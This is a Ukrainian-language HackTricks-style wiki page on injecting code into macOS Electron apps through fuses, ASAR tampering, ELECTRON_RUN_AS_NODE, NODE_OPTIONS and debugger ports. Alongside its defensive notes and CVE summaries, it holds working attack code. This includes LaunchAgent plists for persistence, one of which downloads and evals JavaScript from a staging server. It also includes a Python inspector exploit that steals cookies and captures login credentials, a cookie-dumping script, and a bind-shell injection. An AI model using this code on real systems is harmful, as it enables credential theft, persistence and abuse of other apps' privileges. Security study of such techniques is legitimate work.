# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Ін’єкція коду в програми Electron для macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Основна інформація

Якщо ви не знаєте, що таке Electron, [**тут можна знайти багато інформації**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). А поки просто знайте, що Electron запускає **node**.\
А в node є деякі **параметри** та **змінні середовища** , за допомогою яких можна **змусити його виконувати інший код** замість указаного файлу.

Про необхідну для різних платформ можливість локального запису, а також про шляхи ASAR і знімків V8 див. у матеріалі [Локальна ін’єкція коду в Electron і втручання у знімки](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Запобіжники Electron

[**Запобіжники Electron**](https://www.electronjs.org/docs/latest/tutorial/fuses) — це параметри, що задаються під час збирання бінарного файла Electron. Вони керують необов’язковими функціями середовища виконання та завантаженням коду застосунку. Захист залежить від конфігурації упакованого застосунку.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: якщо вимкнено, це запобігає використанню змінної середовища **`ELECTRON_RUN_AS_NODE`** для ін’єкції коду.
- **`EnableNodeCliInspectArguments`**: якщо вимкнено, такі параметри, як `--inspect` і `--inspect-brk`, не враховуються. Це унеможливлює ін’єкцію коду таким способом.
- **`EnableEmbeddedAsarIntegrityValidation`**: вмикає **перевірку під час виконання Electron** для `app.asar`, а не перевірку підпису архіву в macOS. Electron перевіряє його заголовок за хешем, наданим під час пакування, і завершує роботу, якщо очікуваний хеш відсутній або не збігається.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: обмежує пошук точки входу застосунку файлом **`app.asar`**, вилучаючи резервні варіанти **`app`** і **`default_app.asar`** . У поєднанні з перевіркою цілісності ASAR це захищає шлях пошуку коду застосунку. Це не гарантує захисту від усіх механізмів завантаження коду під час виконання.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: якщо ввімкнено, процес браузера використовує файл `browser_v8_context_snapshot.bin` як знімок V8.

Ще один цікавий запобіжник, який не перешкоджає ін’єкції коду:

- **EnableCookieEncryption**: якщо ввімкнено, файли cookie на диску шифруються за допомогою криптографічних ключів на рівні ОС.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Перевірка запобіжників Electron

Ви можете **перевірити ці прапорці** у програмі за допомогою:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Зміна запобіжників Electron

Як [**зазначено в документації**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), конфігурація **запобіжників Electron** зберігається всередині **двійкового файлу Electron** , у якому десь міститься рядок **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

У програмах для macOS це зазвичай тут: `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Цей файл можна завантажити в [https://hexed.it/](https://hexed.it/) і пошукати попередній рядок. Після цього рядка в ASCII можна побачити число «0» або «1», яке вказує, чи вимкнено або ввімкнено кожен запобіжник. Просто змініть шістнадцятковий код (`0x30` — це `0`, а `0x31` — це `1`), щоб **змінити значення запобіжників**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Зауважте, що якщо спробувати **перезаписати** двійковий файл **`Electron Framework`** усередині програми, змінивши ці байти, програма не запуститься.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE через додавання коду до застосунків Electron

Застосунок Electron може використовувати **зовнішні файли JS/HTML** , тому зловмисник може впровадити в них код, підпис якого не перевірятиметься, і виконати довільний код у контексті застосунку.

> [!CAUTION]
> Однак наразі є 2 обмеження:
>
> - Для зміни застосунку **потрібен** дозвіл **`kTCCServiceSystemPolicyAppBundles`** , тож за замовчуванням це більше неможливо.
> - **`EnableEmbeddedAsarIntegrityValidation`** і **`OnlyLoadAppFromAsar`** — це налаштування **бінарного файла Electron**, а не властивості архіву ASAR. В Electron обидва параметри **вимкнено за замовчуванням** . Видавець програми має ввімкнути їх під час пакування; перевірте фактичну збірку, а не припускайте, що їх увімкнено.<sup>[[1]](#references)</sup>
>
> Це ускладнює (або унеможливлює) цей шлях атаки.

Зауважте, що вимогу **`kTCCServiceSystemPolicyAppBundles`** можна обійти, скопіювавши застосунок до іншого каталогу (наприклад, **`/tmp`**), перейменувавши папку **`app.app/Contents`** на **`app.app/NotCon`**, **змінивши** файл **asar** і додавши до нього **шкідливий** код, повернувши назву **`app.app/Contents`** і запустивши його.<sup>[[5]](#references)</sup>

Розпакувати код із файлу asar можна за допомогою:

```bash
npx asar extract app.asar app-decomp
```

А після внесення змін запакувати його знову можна за допомогою:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE за допомогою ELECTRON_RUN_AS_NODE

Згідно з [**документацією**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), якщо встановити цю змінну середовища, процес запуститься як звичайний процес Node.js.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Якщо запобіжник **`RunAsNode`** вимкнено, змінна середовища **`ELECTRON_RUN_AS_NODE`** ігноруватиметься, і це не спрацює.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Ін’єкція через plist-файл програми

Як [**запропоновано тут**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), цю змінну середовища можна використати у plist для забезпечення постійної присутності:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE за допомогою `NODE_OPTIONS`

Збережіть корисне навантаження в окремому файлі та виконайте його:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Якщо запобіжник **`EnableNodeOptionsEnvironmentVariable`** **вимкнено**, під час запуску застосунок **ігноруватиме** змінну середовища **NODE_OPTIONS** , якщо не встановлено змінну середовища **`ELECTRON_RUN_AS_NODE`** , яку також буде **проігноровано** , якщо запобіжник **`RunAsNode`** вимкнено.
>
> Якщо не встановити **`ELECTRON_RUN_AS_NODE`** , з’явиться така **помилка**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Ін’єкція через plist-файл програми

Можна зловживати цією змінною середовища у plist-файлі, щоб забезпечити закріплення в системі, додавши такі ключі:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE через інспектування

Згідно з [**цим**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), якщо запустити програму Electron із такими прапорцями, як **`--inspect`**, **`--inspect-brk`** і **`--remote-debugging-port`**, **порт налагодження буде відкрито** , і до нього можна буде підключитися (наприклад, із Chrome через `chrome://inspect`), після чого ви зможете **впроваджувати в нього код** або навіть запускати нові процеси.<sup>[[7]](#references)</sup>\
Наприклад:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

У [**цій публікації в блозі**](https://hackerone.com/reports/1274695) цю можливість налагодження використовують, щоб змусити headless Chrome **завантажувати довільні файли в довільні місця**.<sup>[[8]](#references)</sup>

> [!TIP]
> Якщо програма має власний спосіб перевіряти, чи встановлено змінні середовища або параметри, як-от `--inspect`, можна спробувати **обійти** цю перевірку під час виконання за допомогою аргументу `--inspect-brk`, який **зупинить виконання** на початку роботи програми, після чого можна виконати обхід (наприклад, перезаписавши аргументи або змінні середовища поточного процесу).

Наведений нижче приклад — експлойт: стежачи за запуском програми з параметром `--inspect-brk`, можна було обійти наявний у ній власний захист (перезаписавши параметри процесу, щоб вилучити `--inspect-brk`), а потім впровадити корисне навантаження JS для викрадення файлів cookie й облікових даних програми:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Якщо запобіжник **`EnableNodeCliInspectArguments`** вимкнено, програма **ігноруватиме параметри Node.js** (наприклад, `--inspect`) під час запуску, якщо не встановлено змінну середовища **`ELECTRON_RUN_AS_NODE`** . Її також буде **проігноровано** , якщо запобіжник **`RunAsNode`** вимкнено.
>
> Однак можна й далі використовувати **параметр Electron `--remote-debugging-port=9229`** , але попереднє корисне навантаження не працюватиме для запуску інших процесів.

За допомогою параметра **`--remote-debugging-port=9222`** можна викрасти деякі дані з програми Electron, наприклад **історію** (за допомогою GET-запитів) або **файли cookie** браузера (оскільки їх **розшифровано** всередині браузера, а є **кінцева точка JSON** , яка їх надає).

Дізнатися, як це зробити, можна [**тут**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) та [**тут**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), а також скористатися автоматичним інструментом [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) або простим скриптом на кшталт:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Ін’єкція через plist-файл програми

Можна зловживати цією змінною середовища у plist-файлі, щоб забезпечити закріплення в системі, додавши такі ключі:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Обхід TCC із використанням старих версій

> [!TIP]
> Демон TCC у macOS не перевіряє версію запущеної програми. Тож якщо **не вдається впровадити код у програму Electron** жодним із попередніх способів, можна завантажити попередню версію програми й упровадити код у неї, оскільки вона все одно матиме привілеї TCC (якщо цьому не завадить кеш довіри).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Запуск коду, відмінного від JS

Попередні методи дають змогу виконувати **код JS у процесі програми Electron**. Однак пам’ятайте, що **дочірні процеси працюють у тому самому профілі ізольованого середовища** , що й батьківська програма, та **успадковують її дозволи TCC**.\
Тому, якщо ви хочете зловживати правами entitlements, щоб отримати доступ, наприклад, до камери чи мікрофона, можна просто **запустити інший двійковий файл із процесу**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Відомі вразливості Electron для macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 — обхід перевірки цілісності ASAR

У Electron ≤22.3.23 та різних попередніх випусках версій 23–27 зловмисник із правом запису до папки `.app/Contents/Resources` міг обійти злиття `embeddedAsarIntegrityValidation` **і** `onlyLoadAppFromAsar`. Помилка полягала в *плутанині типів файлів* у засобі перевірки цілісності, через яку спеціально створений **каталог із назвою `app.asar`** завантажувався замість перевіреного архіву. Тож будь-який JavaScript-код, розміщений у цьому каталозі, виконувався під час запуску програми. Отже, навіть постачальники, які дотримувалися рекомендацій із посилення захисту та ввімкнули обидва злиття, усе одно залишалися вразливими в macOS.<sup>[[3]](#references)</sup>

Виправлені версії Electron: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** і **27.0.0-alpha.7**. Зловмисники, які виявлять програму зі старішою версією, можуть замінити `Contents/Resources/app.asar` власним каталогом і виконувати код із дозволами TCC програми.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Кластер CVE 2024 року, пов’язаний із «RunAsNode» / «enableNodeCliInspectArguments»

У січні 2024 року низка CVE (від CVE-2024-23738 до CVE-2024-23743) виявила, що в багатьох програмах Electron злиття **RunAsNode** і **EnableNodeCliInspectArguments** досі ввімкнені. Тому локальний зловмисник може повторно запустити програму зі змінною середовища `ELECTRON_RUN_AS_NODE=1` або прапорцями на кшталт `--inspect-brk`, перетворивши її на *універсальний* процес Node.js, який успадкує всі дозволи програми в ізольованому середовищі та дозволи TCC.<sup>[[4]](#references)</sup>

Хоча команда Electron оскаржила оцінку «критичний рівень» і зауважила, що зловмисник і так має отримати можливість виконувати код локально, ця проблема все одно корисна після експлуатації, оскільки перетворює будь-який вразливий пакет Electron на бінарний файл, що *використовує наявні в системі засоби* і може, наприклад, для читання контактів, фотографій та інших конфіденційних ресурсів, до яких настільній програмі раніше надали доступ.<sup>[[4]](#references)</sup>

Рекомендації із захисту від розробників Electron:<sup>[[4]](#references)</sup>

* Вимикайте злиття `RunAsNode` і `EnableNodeCliInspectArguments` у виробничих збірках.
* Якщо програмі справді потрібен допоміжний процес Node.js, використовуйте новіший API **UtilityProcess** , а не вмикайте ці злиття знову. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Автоматичне впровадження

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Інструмент [**electroniz3r**](https://github.com/r3ggi/electroniz3r) можна легко використовувати, щоб **знаходити встановлені вразливі програми Electron** та впроваджувати в них код. Цей інструмент спробує скористатися методом **`--inspect`** :<sup>[[5]](#references)</sup>

Його потрібно скомпілювати самостійно; використовувати його можна так:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki призначений для встановлення бекдора в програми Electron шляхом заміни файлів JavaScript програм файлами JavaScript для командування й керування Loki.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Запобіжники Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Ін’єкція в macOS через сторонні фреймворки — TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Обхід перевірки цілісності ASAR через плутанину з типом файлу (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Заява щодо CVE, пов’язаних із «runAsNode», — Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 — ELECTRONізуємо приватність macOS: нова зброя у вашому арсеналі Red Team — Войцех Регула](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Змінні середовища | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Чому застосунки Electron не можуть надійно зберігати ваші секрети: параметр --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Звіт HackerOne №1274695 — налагодження Electron використали для завантаження довільних файлів](https://hackerone.com/reports/1274695)
- [9] [Руки в банці з печивом: викрадення файлів cookie через порт віддаленого налагоджувача Chromium — SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Усунення проблем із викраденням файлів cookie за допомогою віддаленого налагоджувача Chromium — slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Цілісність ASAR — Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
